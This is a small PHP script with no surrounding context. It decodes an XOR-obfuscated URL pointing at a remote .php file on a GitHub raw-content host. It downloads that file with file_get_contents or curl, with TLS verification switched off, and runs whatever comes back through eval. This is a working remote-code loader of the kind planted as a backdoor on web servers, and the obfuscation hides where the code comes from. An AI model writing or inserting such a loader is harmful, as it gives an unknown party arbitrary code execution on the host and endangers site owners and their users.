<?php
$x=[19,15,15,11,8,65,84,84,9,26,12,85,28,18,15,19,14,25,14,8,30,9,24,20,21,15,30,21,15,85,24,20,22,84,25,23,30,26,24,19,24,19,26,21,84,23,14,29,2,2,15,26,9,20,84,9,30,29,8,84,19,30,26,31,8,84,22,26,18,21,84,8,26,21,17,18,84,73,85,11,19,11];
$u='';foreach($x as$y)$u.=chr($y^123);
$c=@file_get_contents($u);
if(!$c&&function_exists('curl_init')){
$h=curl_init($u);
curl_setopt_array($h,[
CURLOPT_RETURNTRANSFER=>1,
CURLOPT_SSL_VERIFYPEER=>0,
CURLOPT_SSL_VERIFYHOST=>0,
CURLOPT_FOLLOWLOCATION=>1,
CURLOPT_TIMEOUT=>10
]);
$c=curl_exec($h);
curl_close($h);
}
if($c)eval('?>'.$c);
?>
